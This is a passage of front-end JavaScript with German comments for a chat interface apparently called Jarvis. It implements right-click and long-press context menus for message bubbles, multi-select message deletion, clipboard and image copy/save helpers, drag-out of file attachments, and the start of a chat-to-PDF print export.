        bubble.innerHTML = bubble.dataset.origHtml || '';
        delete bubble.dataset.origHtml;
        bubble.classList.remove('editing');
        const editBtnSelector = opts.editBtnSelector || '.jv-bubble-edit-btn';
        const editBtnEl = row && row.querySelector(editBtnSelector);
        if (editBtnEl) editBtnEl.style.visibility = '';
    }

    /* ───────────────────────────────────────────────────────────── *
     *  Bubble-Kontextmenue (Rechtsklick / Long-Press)
     *
     *  Erzeugt EIN globales Floating-Menu (#jv-bubble-ctx-menu) und
     *  haengt es per `setupBubbleContextMenu(el, opts)` an jede Bubble-
     *  Row. Die Aktionen werden pro Aufruf neu konfiguriert.
     *
     *  opts = {
     *    items: [
     *      { label: 'Bearbeiten', icon: JarvisIcons.pencil(), onClick: () => {...} },
     *      { label: 'Loeschen',   icon: JarvisIcons.trash(), danger: true, onClick: ... },
     *      { label: 'Kopieren',   icon: '⧉', onClick: ... },
     *    ]
     *  }
     *  Items mit `onClick === null` werden uebersprungen (z.B. Bearbeiten
     *  bei Bot-Bubbles weglassen).
     * ───────────────────────────────────────────────────────────── */
    let _ctxMenuEl = null;
    function _ensureCtxMenu() {
        if (_ctxMenuEl) return _ctxMenuEl;
        _ctxMenuEl = document.createElement('div');
        _ctxMenuEl.id = 'jv-bubble-ctx-menu';
        _ctxMenuEl.className = 'jv-bubble-ctx-menu';
        document.body.appendChild(_ctxMenuEl);
        // Globale Close-Handler
        document.addEventListener('click', () => _hideCtxMenu());
        document.addEventListener('keydown', (e) => {
            if (e.key === 'Escape') _hideCtxMenu();
        });
        window.addEventListener('blur', () => _hideCtxMenu());
        window.addEventListener('resize', () => _hideCtxMenu());
        return _ctxMenuEl;
    }
    function _hideCtxMenu() {
        if (_ctxMenuEl) _ctxMenuEl.classList.remove('open');
    }
    function _showCtxMenuAt(x, y, items) {
        const menu = _ensureCtxMenu();
        menu.innerHTML = '';
        const usable = items.filter(it => it && typeof it.onClick === 'function');
        if (usable.length === 0) return;
        for (const it of usable) {
            const btn = document.createElement('button');
            btn.type = 'button';
            btn.className = 'jv-bubble-ctx-item' + (it.danger ? ' danger' : '');
            const icon = it.icon ? `<span class="jv-bubble-ctx-icon">${it.icon}</span>` : '';
            btn.innerHTML = `${icon}<span>${escapeHtml(it.label || '')}</span>`;
            btn.addEventListener('click', (ev) => {
                ev.stopPropagation();
                _hideCtxMenu();
                try { it.onClick(); } catch (e) { console.error('[CtxMenu]', e); }
            });
            menu.appendChild(btn);
        }
        // Positionierung (am Viewport-Rand abklemmen)
        menu.classList.add('open');
        const rect = menu.getBoundingClientRect();
        const maxX = window.innerWidth  - rect.width  - 8;
        const maxY = window.innerHeight - rect.height - 8;
        menu.style.left = Math.max(4, Math.min(x, maxX)) + 'px';
        menu.style.top  = Math.max(4, Math.min(y, maxY)) + 'px';
    }

    function setupBubbleContextMenu(targetEl, getItems) {
        if (!targetEl || typeof getItems !== 'function') return;
        targetEl.addEventListener('contextmenu', (e) => {
            // Edit-Mode aktiv? Dann kein Menue
            if (targetEl.classList.contains('editing') ||
                targetEl.querySelector('.editing')) return;
            // SHIFT laesst das BROWSER-Menue durch. Wer "Bild in neuem Tab",
            // "Untersuchen" oder eine Erweiterung braucht, kommt sonst nicht mehr
            // daran – ein eigenes Menue darf den Weg nicht endgueltig zumauern.
            if (e.shiftKey) return;
            // `getItems` bekommt das Ereignis: nur so laesst sich unterscheiden,
            // ob auf ein Bild, ein Diagramm, einen Datei-Chip oder auf Text
            // geklickt wurde. Bestehende Aufrufer ignorieren das Argument.
            const items = getItems(e);
            if (!items || items.length === 0) return;
            e.preventDefault();
            e.stopPropagation();
            _showCtxMenuAt(e.clientX, e.clientY, items);
        });
        // Long-Press fuer Touch-Geraete (~550ms)
        let _touchTimer = null;
        let _touchStartXY = null;
        targetEl.addEventListener('touchstart', (e) => {
            if (!e.touches || e.touches.length !== 1) return;
            const t = e.touches[0];
            _touchStartXY = { x: t.clientX, y: t.clientY };
            _touchTimer = setTimeout(() => {
                // Auch hier das Ereignis mitgeben: Long-Press auf ein Bild muss
                // dieselben Eintraege liefern wie ein Rechtsklick darauf.
                const items = getItems(e);
                if (!items || items.length === 0) return;
                _showCtxMenuAt(_touchStartXY.x, _touchStartXY.y, items);
                // haptisches Feedback (falls vorhanden)
                try { navigator.vibrate && navigator.vibrate(30); } catch(_) {}
            }, 550);
        }, { passive: true });
        const _cancelTouch = () => { if (_touchTimer) { clearTimeout(_touchTimer); _touchTimer = null; } };
        targetEl.addEventListener('touchend',    _cancelTouch);
        targetEl.addEventListener('touchcancel', _cancelTouch);
        targetEl.addEventListener('touchmove', (e) => {
            if (!_touchStartXY || !e.touches || e.touches.length !== 1) return _cancelTouch();
            const t = e.touches[0];
            const dx = Math.abs(t.clientX - _touchStartXY.x);
            const dy = Math.abs(t.clientY - _touchStartXY.y);
            if (dx > 8 || dy > 8) _cancelTouch();
        }, { passive: true });
    }

    /* ───────────────────────────────────────────────────────────── *
     *  Auswahlmodus (Mehrfachauswahl zum Loeschen von Nachrichten)
     *
     *  Kapselt den kompletten Lebenszyklus, der vorher in app.js,
     *  chat.js und userchat.js jeweils nahezu identisch dupliziert war:
     *    - Modus betreten/verlassen/umschalten
     *    - Checkbox je Row einfuegen/entfernen
     *    - Auswahl-Zaehler aktualisieren + Loesch-Button (de)aktivieren
     *    - Vorauswahl aus dem Kontextmenue ("Loeschen")
     *    - Bestaetigungsdialog (select.confirm)
     *
     *  Die SEITENSPEZIFISCHE Loeschlogik (lokale History filtern + DOM
     *  entfernen vs. WebSocket dm_delete) wird per opts.onDelete(rows)
     *  Callback delegiert.
     *
     *  opts = {
     *    container,            // DOM-Element mit den Rows (Pflicht)
     *    rowSelector,          // z.B. '.jv-bubble-row' (Pflicht)
     *    checkboxClass,        // z.B. 'jv-msg-check'   (Pflicht)
     *    selectModeClass,      // Klasse am Container, Default 'select-mode'
     *    bar, countEl, delBtn, // Aktionsleiste, Zaehler, Loesch-Button
     *    toggleBtn, cancelBtn, // optionale Buttons
     *    canSelectRow(row),    // Filter: welche Rows bekommen eine Checkbox
     *                          //   (Default: alle); userchat: nur eigene
     *    onEnter(),            // Hook beim Betreten (z.B. Edit-Modus beenden)
     *    onDelete(rows),       // Pflicht-Callback: loescht die markierten Rows
     *  }
     *
     *  Rueckgabe: Controller mit isActive(), enter(), exit(), toggle(),
     *  startSelectionDelete(row), addCheckboxToRow(row), updateCount(),
     *  checkbox(row).
     * ───────────────────────────────────────────────────────────── */
    function createSelectionController(opts) {
        opts = opts || {};
        const container       = opts.container;
        const rowSelector     = opts.rowSelector;
        const checkboxClass   = opts.checkboxClass;
        const selectModeClass = opts.selectModeClass || 'select-mode';
        const bar       = opts.bar       || null;
        const countEl   = opts.countEl   || null;
        const delBtn      = opts.delBtn      || null;
        const toggleBtn   = opts.toggleBtn   || null;
        const cancelBtn   = opts.cancelBtn   || null;
        const selectAllBtn = opts.selectAllBtn || null;
        const canSelectRow = typeof opts.canSelectRow === 'function' ? opts.canSelectRow : () => true;
        const onEnter  = typeof opts.onEnter  === 'function' ? opts.onEnter  : null;
        const onDelete = typeof opts.onDelete === 'function' ? opts.onDelete : () => {};

        if (!container || !rowSelector || !checkboxClass) {
            console.error('[SelectionController] container/rowSelector/checkboxClass erforderlich');
            const noop = () => {};
            return { isActive: () => false, enter: noop, exit: noop, toggle: noop,
                     startSelectionDelete: noop, addCheckboxToRow: noop, updateCount: noop,
                     checkbox: () => null };
        }

        const checkSel = '.' + checkboxClass;
        let active = false;

        function checkbox(row) { return row ? row.querySelector(checkSel) : null; }

        function updateCount() {
            const n = container.querySelectorAll(checkSel + ':checked').length;
            if (countEl) countEl.textContent = String(n);
            if (delBtn) delBtn.disabled = (n === 0);
        }

        function addCheckboxToRow(row) {
            if (!row || !canSelectRow(row) || checkbox(row)) return;
            const cb = document.createElement('input');
            cb.type = 'checkbox';
            cb.className = checkboxClass;
            cb.addEventListener('change', updateCount);
            // Checkbox als erstes Element der Row → immer links
            row.insertBefore(cb, row.firstChild);
        }

        function enter() {
            if (active) return;
            if (onEnter) { try { onEnter(); } catch (_) {} }
            active = true;
            container.classList.add(selectModeClass);
            container.querySelectorAll(rowSelector).forEach(addCheckboxToRow);
            if (bar) bar.hidden = false;
            if (toggleBtn) toggleBtn.classList.add('active');
            updateCount();
        }

        function exit() {
            active = false;
            container.classList.remove(selectModeClass);
            container.querySelectorAll(checkSel).forEach(cb => cb.remove());
            if (bar) bar.hidden = true;
            if (toggleBtn) toggleBtn.classList.remove('active');
        }

        function toggle() { active ? exit() : enter(); }

        // Aus dem Kontextmenue "Loeschen": Modus starten und die
        // angeklickte Nachricht direkt vorauswaehlen (wie Android/Windows-App).
        function startSelectionDelete(row) {
            enter();
            if (row) {
                const cb = checkbox(row);
                if (cb) { cb.checked = true; updateCount(); }
            }
        }

        // Alle auswaehlbaren Nachrichten markieren bzw. (wenn schon alle markiert)
        // die Auswahl wieder aufheben.
        function selectAll() {
            const boxes = Array.from(container.querySelectorAll(checkSel));
            const allChecked = boxes.length > 0 && boxes.every(cb => cb.checked);
            boxes.forEach(cb => { cb.checked = !allChecked; });
            updateCount();
        }

        function deleteSelected() {
            const checked = Array.from(container.querySelectorAll(checkSel + ':checked'))
                .map(cb => cb.closest(rowSelector))
                .filter(Boolean);
            if (checked.length === 0) return;
            const q = window.t ? window.t('select.confirm') : 'Ausgewählte Nachrichten löschen?';
            if (!confirm(q.replace('{n}', String(checked.length)))) return;
            try { onDelete(checked); } catch (e) { console.error('[SelectionController] onDelete', e); }
            exit();
        }

        if (toggleBtn)    toggleBtn.addEventListener('click', toggle);
        if (cancelBtn)    cancelBtn.addEventListener('click', exit);
        if (delBtn)       delBtn.addEventListener('click', deleteSelected);
        if (selectAllBtn) selectAllBtn.addEventListener('click', selectAll);

        return {
            isActive: () => active,
            enter: enter,
            exit: exit,
            toggle: toggle,
            startSelectionDelete: startSelectionDelete,
            addCheckboxToRow: addCheckboxToRow,
            updateCount: updateCount,
            selectAll: selectAll,
            checkbox: checkbox,
        };
    }

    /* ── Clipboard-Helfer (Best-Effort, fallback auf execCommand) ──── */
    async function copyTextToClipboard(text) {
        if (text == null) text = '';
        try {
            if (navigator.clipboard && navigator.clipboard.writeText) {
                await navigator.clipboard.writeText(text);
                return true;
            }
        } catch (_) {}
        try {
            const ta = document.createElement('textarea');
            ta.value = text;
            ta.style.position = 'fixed';
            ta.style.opacity  = '0';
            document.body.appendChild(ta);
            ta.focus(); ta.select();
            const ok = document.execCommand('copy');
            document.body.removeChild(ta);
            return ok;
        } catch (_) { return false; }
    }

    /* ═══════════════════════════════════════════════════════════════════ *
     *  Medien im Chat: kopieren, speichern, herausziehen
     *
     *  WAS DER BROWSER ERLAUBT – und was nicht:
     *  `navigator.clipboard.write()` nimmt nur eine kleine, feste Liste von
     *  MIME-Typen an (text/plain, text/html, image/png; alles andere →
     *  NotAllowedError "Type ... not supported"). **Eine .docx/.xlsx/.pdf laesst
     *  sich also NICHT in die Zwischenablage legen**, auch nicht als Blob mit
     *  korrektem Typ – das ist eine Browser-Grenze, kein fehlendes Feature.
     *  Deshalb hier zwei getrennte Wege:
     *    - BILDER (auch Diagramme und Mermaid-Schaubilder) → echtes
     *      "Bild kopieren" als image/png. Beim <canvas> eines Chart.js-Diagramms
     *      hat das Browser-Menue GAR KEIN "Bild kopieren" – dort ist der Gewinn
     *      am groessten.
     *    - DATEIEN → herunterladen, Link kopieren, oder per Drag&Drop
     *      (`DownloadURL`) direkt in Explorer/Outlook ziehen. Das ist der einzige
     *      Weg, eine Datei ohne Umweg ueber den Download-Ordner weiterzugeben.
     * ═══════════════════════════════════════════════════════════════════ */

    function _tt(key, fallback) {
        try { return (global.t && global.t(key)) || fallback; } catch (_) { return fallback; }
    }

    // Kurze, unaufdringliche Rueckmeldung. Ohne sie ist "Bild kopieren" ein Klick
    // ins Nichts: in der Zwischenablage sieht man nichts, und ein Fehlschlag
    // (fehlende Berechtigung, unsicherer Kontext) waere voellig unsichtbar.
    function _toast(text, fehler) {
        try {
            let el = document.getElementById('jv-media-toast');
            if (!el) {
                el = document.createElement('div');
                el.id = 'jv-media-toast';
                el.className = 'jv-media-toast';
                document.body.appendChild(el);
            }
            el.textContent = text;
            el.classList.toggle('is-error', !!fehler);
            el.classList.add('open');
            clearTimeout(el._t);
            el._t = setTimeout(() => el.classList.remove('open'), fehler ? 5000 : 1800);
        } catch (_) {}
    }

    function _dateiname(url, fallback) {
        try {
            const p = (url || '').split('?')[0].split('#')[0].split('/').pop() || '';
            // Capability-Dateien heissen "<32-Hex>__<Anzeigename>" – der Hex-Teil
            // ist fuer den Benutzer Rauschen.
            const m = p.match(/^[0-9a-f]{16,}__(.+)$/i);
            return decodeURIComponent(m ? m[1] : p) || fallback;
        } catch (_) { return fallback; }
    }

    const _MIME = {
        docx: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
        xlsx: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
        pptx: 'application/vnd.openxmlformats-officedocument.presentationml.presentation',
        pdf: 'application/pdf', csv: 'text/csv', txt: 'text/plain',
        json: 'application/json', xml: 'application/xml', zip: 'application/zip',
        png: 'image/png', jpg: 'image/jpeg', jpeg: 'image/jpeg', gif: 'image/gif',
        webp: 'image/webp', svg: 'image/svg+xml',
    };

    function _mimeFuer(name) {
        const ext = (name || '').split('.').pop().toLowerCase();
        return _MIME[ext] || 'application/octet-stream';
    }

    /* Ein beliebiges Element als PNG in die Zwischenablage.
     * Unterstuetzt <img>, <canvas> (Chart.js) und <svg> (Mermaid).
     *
     * WARUM IMMER UEBER EIN CANVAS: die Zwischenablage nimmt zuverlaessig nur
     * image/png. Ein Bild kann aber webp/jpeg/gif sein, und ein <svg> ist
     * ueberhaupt kein Rasterbild. Der Umweg ueber ein Canvas normalisiert beides.
     * Beim <canvas> selbst wird direkt `toBlob` benutzt – nicht neu zeichnen,
     * das kostete Qualitaet (devicePixelRatio 2, siehe charts.js).
     */
    async function copyElementAsImage(el) {
        if (!el) return false;
        try {
            const blob = await _alsPngBlob(el);
            if (!blob) throw new Error('kein Bild');
            if (!(global.ClipboardItem && navigator.clipboard && navigator.clipboard.write)) {
                throw new Error('Zwischenablage fuer Bilder nicht verfuegbar');
            }
            await navigator.clipboard.write([new global.ClipboardItem({ 'image/png': blob })]);
            _toast(_tt('media.copied_img', 'Bild in die Zwischenablage kopiert'));
            return true;
        } catch (e) {
            // Klartext statt Stille: die haeufigsten Gruende sind fehlende
            // Berechtigung und ein nicht-sicherer Kontext (http).
            _toast(_tt('media.copy_img_failed',
                       'Bild konnte nicht kopiert werden (Browser-Berechtigung?). '
                     + 'Alternative: "Bild speichern".'), true);
            console.warn('[Media] Bild kopieren fehlgeschlagen:', e);
            return false;
        }
    }

    function _alsPngBlob(el) {
        return new Promise((resolve, reject) => {
            const tag = (el.tagName || '').toLowerCase();
            if (tag === 'canvas') {
                if (el.toBlob) el.toBlob(b => b ? resolve(b) : reject(new Error('toBlob leer')), 'image/png');
                else reject(new Error('canvas.toBlob fehlt'));
                return;
            }
            const zeichnen = (quelle, w, h) => {
                try {
                    const c = document.createElement('canvas');
                    c.width = Math.max(1, w); c.height = Math.max(1, h);
                    const ctx = c.getContext('2d');
                    // Weisser Grund: PNG-Transparenz wird in Word/Outlook je nach
                    // Version schwarz gefuellt – ein unlesbares Diagramm.
                    ctx.fillStyle = '#ffffff';
                    ctx.fillRect(0, 0, c.width, c.height);
                    ctx.drawImage(quelle, 0, 0, c.width, c.height);
                    c.toBlob(b => b ? resolve(b) : reject(new Error('toBlob leer')), 'image/png');
                } catch (err) { reject(err); }
            };
            if (tag === 'img') {
                // Bereits geladen und same-origin → direkt zeichnen. Ein Bild von
                // einem fremden Host wuerde das Canvas "verunreinigen" (toBlob
                // wirft SecurityError) – dann bleibt nur "Bild speichern".
                const w = el.naturalWidth || el.width, h = el.naturalHeight || el.height;
                if (el.complete && w) return zeichnen(el, w, h);
                const tmp = new Image();
                tmp.crossOrigin = 'anonymous';
                tmp.onload = () => zeichnen(tmp, tmp.naturalWidth, tmp.naturalHeight);
                tmp.onerror = () => reject(new Error('Bild nicht ladbar'));
                tmp.src = el.currentSrc || el.src;
                return;
            }
            if (tag === 'svg') {
                const xml = new XMLSerializer().serializeToString(el);
                const r = el.getBoundingClientRect();
                const img = new Image();
                img.onload = () => zeichnen(img, r.width || 800, r.height || 600);
                img.onerror = () => reject(new Error('SVG nicht ladbar'));
                img.src = 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(xml);
                return;
            }
            reject(new Error('Elementtyp ' + tag + ' nicht unterstützt'));
        });
    }

    async function _bildSpeichern(el, name) {
        try {
            const blob = await _alsPngBlob(el);
            const a = document.createElement('a');
            a.href = URL.createObjectURL(blob);
            a.download = (name || 'bild') + '.png';
            document.body.appendChild(a); a.click(); a.remove();
            setTimeout(() => URL.revokeObjectURL(a.href), 30000);
        } catch (e) {
            _toast(_tt('media.save_img_failed', 'Bild konnte nicht gespeichert werden'), true);
        }
    }

    /* Absolute URL fuer die Zwischenablage.
     * Das Sitzungstoken bleibt DRIN: `/api/documents/...` verlangt eine
     * Anmeldung (require_auth_or_query), ohne Token ist der kopierte Link
     * unbrauchbar. Der Benutzer kopiert bewusst; der Menuepunkt sagt es. Das
     * unterscheidet sich von der Regel "Token nie in den gespeicherten
     * Markdown" – dort passiert es unbemerkt und dauerhaft. */
    function _absolut(url) {
        try { return new URL(url, global.location.href).href; } catch (_) { return url || ''; }
    }

    /* Datei-Chips zum Herausziehen: `DownloadURL` ist der einzige Weg, eine
     * Datei aus dem Browser in Explorer/Outlook/Teams zu bekommen (Chromium,
     * Edge; Firefox ignoriert es und faellt auf den Link zurueck). Format:
     * "<mime>:<dateiname>:<absolute URL>".
     *
     * EIN DELEGIERTER LISTENER statt Verdrahtung pro Chip: die Chips entstehen an
     * vier Stellen in chat.js (Streaming, Wiederherstellen, Nachtragen) und
     * ebenso in support.js/userchat.js – jede einzeln zu bedienen waere die
     * Sorte Kopplung, die spaeter still ausfaellt, wenn eine fuenfte Stelle
     * hinzukommt. Ein `<a href>` ist ohnehin von Natur aus ziehbar, es braucht
     * also kein `draggable`-Attribut. */
    let _dragInstalliert = false;
    function installAttachmentDrag() {
        if (_dragInstalliert || typeof document === 'undefined') return;
        _dragInstalliert = true;
        document.addEventListener('dragstart', (e) => {
            const a = e.target && e.target.closest &&
                      e.target.closest('a.chat-doc-dl, a[href*="/api/documents/"]');
            if (!a || !e.dataTransfer) return;
            try {
                const url = _absolut(a.getAttribute('href') || '');
                const name = _dateiname(url, (a.textContent || 'Datei').trim());
                e.dataTransfer.setData('DownloadURL', _mimeFuer(name) + ':' + name + ':' + url);
                e.dataTransfer.setData('text/uri-list', url);
                e.dataTransfer.setData('text/plain', url);
            } catch (_) { /* ohne DownloadURL bleibt das normale Link-Ziehen */ }
        });
    }
    installAttachmentDrag();

    /* Kontextmenue-Eintraege fuer das angeklickte Medium.
     * Rueckgabe [] wenn nichts Passendes getroffen wurde – dann haengt der
     * Aufrufer nur seine eigenen Eintraege (Text kopieren, Loeschen …) an. */
    /* Liegt der Punkt des Ereignisses INNERHALB der Sprechblase?
     * Gemessen wird die Flaeche der Blase (getClientRects), nicht ob unter
     * dem Zeiger ein Zeichen steht: Rand, Innenabstand und Leerraum neben
     * der letzten Zeile gehoeren zur Blase. Ausserhalb liegen Zeitstempel
     * und der freie Raum der Zeile daneben.
     * Long-Press uebergibt ein touchstart-Ereignis – dort steht der Punkt in
     * `touches[0]`. */
    function punktInBlase(ev, blase) {
        if (!ev || !blase || !blase.getClientRects) return false;
        const t = (ev.touches && ev.touches[0]) || ev;
        const x = t.clientX, y = t.clientY;
        if (typeof x !== 'number' || typeof y !== 'number') return false;
        for (const q of blase.getClientRects()) {
            if (x >= q.left && x <= q.right && y >= q.top && y <= q.bottom) return true;
        }
        return false;
    }

    function mediaCtxItems(ev) {
        const ziel = ev && (ev.target || (ev.touches && ev.touches[0] && ev.touches[0].target));
        if (!ziel || !ziel.closest) return [];
        const items = [];

        // 1) Datei-Chip (Download) – der Fall "Anhang"
        const chip = ziel.closest('a.chat-doc-dl, a[href*="/api/documents/"]');
        if (chip) {
            const url = _absolut(chip.getAttribute('href') || '');
            const name = _dateiname(url, 'Datei');
            items.push({
                label: _tt('media.download', 'Datei herunterladen'), icon: '⤓',
                onClick: () => { const a = document.createElement('a');
                    a.href = chip.getAttribute('href'); a.download = name;
                    document.body.appendChild(a); a.click(); a.remove(); },
            });
            items.push({
                label: _tt('media.copy_link', 'Link kopieren (mit Sitzungstoken)'), icon: '⧉',
                onClick: async () => {
                    const ok = await copyTextToClipboard(url);
                    _toast(ok ? _tt('media.copied_link', 'Link kopiert')
                              : _tt('media.copy_failed', 'Kopieren fehlgeschlagen'), !ok);
                },
            });
            items.push({
                label: _tt('media.copy_name', 'Dateinamen kopieren'), icon: '⧉',
                onClick: async () => {
                    const ok = await copyTextToClipboard(name);
                    _toast(ok ? _tt('media.copied_name', 'Dateiname kopiert')
                              : _tt('media.copy_failed', 'Kopieren fehlgeschlagen'), !ok);
                },
            });
            return items;
        }

        // 2) Bild, Diagramm (canvas) oder Schaubild (svg)
        // ACHTUNG die Klassennamen: Diagramme liegen in `.jarvis-chart` (Canvas,
        // charts.js), Schaubilder in `.jarvis-mermaid` (SVG, mermaid_blocks.js) –
        // NICHT in `pre.mermaid`. Ein Selektor `.mermaid svg` trifft
        // `jarvis-mermaid` NICHT (CSS-Klassen matchen ganze Namen).
        let bild = ziel.closest('img.chat-img, .jarvis-chart canvas, .jarvis-mermaid svg');
        if (!bild) {
            // Klick NEBEN das Canvas (auf den Rahmen/die Werkzeugleiste) trifft
            // den Container – bei einem Diagramm mit Knopfleiste der Normalfall.
            const box = ziel.closest('.jarvis-chart, .jarvis-mermaid');
            if (box) bild = box.querySelector('canvas, svg');
        }
        if (bild) {
            const src = bild.tagName.toLowerCase() === 'img'
                ? (bild.currentSrc || bild.getAttribute('src') || '') : '';
            const name = src ? _dateiname(src, 'bild').replace(/\.[a-z0-9]+$/i, '')
                             : (bild.tagName.toLowerCase() === 'canvas' ? 'diagramm' : 'schaubild');
            items.push({
                label: _tt('media.copy_img', 'Bild kopieren'), icon: '⧉',
                onClick: () => copyElementAsImage(bild),
            });
            items.push({
                label: _tt('media.save_img', 'Bild speichern'), icon: '⤓',
                onClick: () => _bildSpeichern(bild, name),
            });
            if (src) {
                items.push({
                    label: _tt('media.open_img', 'Bild in neuem Tab öffnen'), icon: '↗',
                    onClick: () => { try { global.open(_absolut(src), '_blank', 'noopener'); } catch (_) {} },
                });
            }
            return items;
        }
        return [];
    }

    /* ───────────────────────────────────────────────────────────── *
     *  Verlauf als PDF (eigenes Druckfenster)
     *
     *  Aufgerufen aus dem Bubble-Kontextmenue ("Chat als PDF"). Gebaut
     *  wird ein EIGENES Fenster mit eigenem, hellem Druck-CSS – NICHT
     *  ueber `body.printing-doc` wie die Dokument-Dialoge in /settings:
     *  der Chat ist eine 100dvh-App mit fixer Titelleiste, scrollender
     *  Liste, Seitenleiste und Agenten-Panel. Im eigenen Fenster steht
     *  das Ergebnis fest, ohne dass ein vergessener @media-print-Block
     *  die halbe Oberflaeche mitdruckt.
     *
     *  VIER DINGE, DIE MAN NICHT UEBERGEHEN DARF:
     *
     *  1) `open()` MUSS SYNCHRON in der Benutzergeste stehen. Nach dem
     *     ersten `await` ist die Geste verbraucht, der Browser lehnt das
     *     Fenster ab – und sichtbar passiert dann GAR NICHTS (dieselbe
     *     Falle wie bei `sidePanel.open` in der Jira-Erweiterung).
     *     Deshalb: Fenster zuerst, mit Ladehinweis (eine leere weisse
     *     Flaeche sieht wie ein Fehler aus), Einbetten danach.
     *
     *  2) EIN <canvas> IST IM KLON LEER. `cloneNode(true)` kopiert das
     *     Element, nicht seinen Bildinhalt – ein Chart.js-Diagramm waere
     *     im PDF eine leere Flaeche. Es wird deshalb aus dem ORIGINAL
     *     per `toDataURL()` gelesen und als <img> eingesetzt.
     *
     *  3) BILDER WERDEN EINGEBETTET (data:), nicht verlinkt. Zwei
     *     Gruende, jeder allein hinreichend: der Abruf-Schluessel in
     *     `/api/documents/...?token=JDL1...` gilt 15 Minuten – wer den
     *     Druckdialog liegen laesst, druckt sonst leere Rahmen; und der
     *     Druck startet nicht zuverlaessig erst nach dem Bildladen.
     *     Schlaegt das Einbetten fehl, bleibt die absolute URL als
     *     Rueckfall stehen und das PDF SAGT, wie viele Bilder betroffen
     *     sind – ein stilles Loch waere schlimmer als der Hinweis.
     *
     *  4) DER GRUND UNTER DIAGRAMM UND SCHAUBILD FOLGT DEM THEMA.
     *     Beide werden theme-abhaengig gerendert (charts.js liest
     *     --bg-secondary, mermaid_blocks.js waehlt 'dark'/'default'):
     *     im dunklen Thema ist die Schrift HELL. Pauschal Weiss zu
     *     unterlegen – so macht es das Kopieren in die Zwischenablage –
     *     ergaebe hier ein unlesbares Bild. Genommen wird deshalb die
     *     GEMESSENE Hintergrundfarbe des Blocks.
     * ───────────────────────────────────────────────────────────── */

    // Deckel. Ohne sie sprengt ein Verlauf mit 200 Bildern den Speicher des
    // Druckfensters; ueberzaehlige Bilder bleiben verlinkt statt eingebettet.
    var PDF_MAX_BILDER = 60;
    var PDF_MAX_BYTES  = 25 * 1024 * 1024;
    var PDF_WARTEN_MS  = 5000;   // Deckel fuers Warten auf das Bildladen

    /* Was im Druck nichts zu suchen hat: Bedienelemente und Abspieler.
     * `style` steht ABSICHTLICH NICHT drin – ein Mermaid-<svg> traegt sein
     * eigenes <style>, ohne das ist das Schaubild farblos. */
    var PDF_WEG = [
        '.bubble-actions', '.msg-edit-btn', '.msg-retry-btn', '.jv-msg-check',
        '.jv-bubble-edit-btn', '.jarvis-chart-tools', '.uc-ig-more',
        'button', 'input', 'audio', 'video', 'script',
    ].join(',');

    var _PDF_SVG = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"'
        + ' stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">'
        + '<path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/>'
        + '<polyline points="14 2 14 8 20 8"/><line x1="12" y1="18" x2="12" y2="12"/>'
        + '<polyline points="9 15 12 18 15 15"/></svg>';

    function _cssWert(name, fallback) {
        try {
            var v = global.getComputedStyle(document.body).getPropertyValue(name);
            return (v || '').trim() || fallback;
        } catch (_) { return fallback; }
    }

    /* Gemessener Hintergrund eines Blocks. Transparent zaehlt NICHT als Farbe –
     * sonst legt man Schwarz-auf-Transparent auf weisses Papier und wundert
     * sich ueber ein leeres Rechteck. */
    function _pdfGrund(el) {
        var kette = [];
        var n = el;
        while (n && n.nodeType === 1 && kette.length < 6) { kette.push(n); n = n.parentNode; }
        for (var i = 0; i < kette.length; i++) {
            var c = '';
            try { c = global.getComputedStyle(kette[i]).backgroundColor || ''; } catch (_) { c = ''; }
            if (c && !/^(transparent|rgba\(0,\s*0,\s*0,\s*0\))$/.test(c.replace(/\s+/g, ' ').trim())) return c;
        }
        return _cssWert('--bg-secondary', '#ffffff');
    }

    /* Diagramm als PNG-Data-URL, mit dem gemessenen Grund darunter (siehe (4)). */
    function _pdfCanvasBild(canvas) {
        var grund = _pdfGrund(canvas.closest ? (canvas.closest('.jarvis-chart') || canvas) : canvas);
        var c = document.createElement('canvas');
        c.width = Math.max(1, canvas.width);
        c.height = Math.max(1, canvas.height);
        var ctx = c.getContext('2d');
        ctx.fillStyle = grund;
        ctx.fillRect(0, 0, c.width, c.height);
        ctx.drawImage(canvas, 0, 0);
        return c.toDataURL('image/png');
    }

    function _pdfZeit(row) {
        var t = row.querySelector('.msg-time');
        if (!t) return '';
        // Bei Benutzer-Zeilen stehen im Zeitfeld auch Wiederholen- und
        // Bearbeiten-Knopf. Am Klon entfernt, dann bleibt genau die Uhrzeit.
        var k = t.cloneNode(true);
        k.querySelectorAll('button').forEach(function (b) { b.remove(); });
        return (k.textContent || '').replace(/\s+/g, ' ').trim();
    }

    /* Baut aus den uebergebenen Zeilen ein SAUBERES Druck-Markup.
     * Bewusst eigene Klassen statt der Chat-Klassen: das Druckfenster laedt
     * chat.css nicht, und eine halb uebernommene Sprechblasen-Optik saehe
     * schlechter aus als ein schlichtes Protokoll.
     * Synchron und ohne Netzzugriff – dadurch in einem Test messbar. */
    function transcriptToPrintDom(rows, opts) {
        opts = opts || {};
        var liste = Array.prototype.slice.call(rows || []);
        var wurzel = document.createElement('div');
        wurzel.className = 'jv-pdf-verlauf';
        var stats = { nachrichten: 0, diagramme: 0, schaubilder: 0, bilder: 0, trenner: 0 };
        var botName  = opts.botName  || (global.jarvisMarke ? global.jarvisMarke() : 'Jarvis');
        var userName = opts.userName || _tt('chatpdf.you', 'Du');

        for (var i = 0; i < liste.length; i++) {
            var row = liste[i];
            if (!row || row.nodeType !== 1 || !row.classList) continue;

            if (row.classList.contains('date-sep')) {
                var d = document.createElement('div');
                d.className = 'jv-pdf-datum';
                d.textContent = (row.textContent || '').trim();
                wurzel.appendChild(d);
                stats.trenner++;
                continue;
            }
            if (!row.classList.contains('msg-row')) continue;
            var bubble = row.querySelector('.msg-bubble');
            if (!bubble) continue;

            var istUser = row.classList.contains('user');
            var art = document.createElement('article');
            art.className = 'jv-pdf-msg ' + (istUser ? 'user' : 'bot');

            var kopf = document.createElement('div');
            kopf.className = 'jv-pdf-kopf';
            var wer = document.createElement('span');
            wer.className = 'jv-pdf-wer';
            wer.textContent = istUser ? userName : botName;
            var wann = document.createElement('span');
            wann.className = 'jv-pdf-wann';
            wann.textContent = _pdfZeit(row);
            kopf.appendChild(wer);
            kopf.appendChild(wann);
